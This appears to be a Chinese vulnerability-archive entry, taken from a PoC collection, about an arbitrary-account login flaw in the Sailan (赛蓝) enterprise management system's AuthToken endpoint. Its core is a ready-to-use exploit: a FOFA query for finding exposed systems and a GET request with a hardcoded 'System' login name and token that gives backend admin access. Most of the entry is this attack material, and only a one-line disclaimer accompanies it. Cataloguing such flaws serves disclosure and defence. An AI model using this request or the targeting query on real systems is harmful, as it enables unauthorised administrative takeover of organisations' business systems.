---
title: 赛蓝企业管理系统AuthToken接口存在任意账号登录漏洞
cve: ''
severity: 中危
type: 认证绕过/未认证
vendor: 赛蓝
product: 赛蓝企业管理系统
published: '2024-08-02'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-7777.html
biupoc_url: https://poc.biu.life/ti/pbFRetxqzpWcckZT-cl1PfxSPD1h6q19fQh1aUV4RxxZdhmi-Dxe6kuK97VOrD1gcqqQThFZbPK9HjL5RF2cnPl_3Iiy7aWm-FjiSRlY3jUYRV2ieDgbYdhMLx2NB7p8
references: []
---

# 赛蓝企业管理系统AuthToken接口存在任意账号登录漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pbFRetxqzpWcckZT-cl1PfxSPD1h6q19fQh1aUV4RxxZdhmi-Dxe6kuK97VOrD1gcqqQThFZbPK9HjL5RF2cnPl_3Iiy7aWm-FjiSRlY3jUYRV2ieDgbYdhMLx2NB7p8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：认证绕过/未认证
- **影响产品**：赛蓝企业管理系统
- **收录日期**：2024-08-02
- **PoC 状态**：Public

## 描述

赛蓝企业管理系统AuthToken接口存在任意账号登录漏洞，该漏洞可直接登录后台。

## PoC

```http
# 赛蓝企业管理系统AuthToken接口存在任意账号登录漏洞



赛蓝企业管理系统AuthToken接口存在任意账号登录漏洞，该漏洞可直接登录后台。



## fofa



```java

body="www.cailsoft.com" || body="赛蓝企业管理系统"

```



## poc



```

GET /AuthToken/Index?loginName=System&token=c94ad0c0aee8b1f23b138484f014131f HTTP/1.1

Host: 

```



![image-20240801195959160](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202408011959230.png)



![image-20240801200007710](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202408012000770.png)
```

独立文件：[`pocs/2024/2024_赛蓝企业管理系统authtoken接口存在任意账号登录漏洞.http`](../../pocs/2024/2024_赛蓝企业管理系统authtoken接口存在任意账号登录漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2024-7777.html
- 无
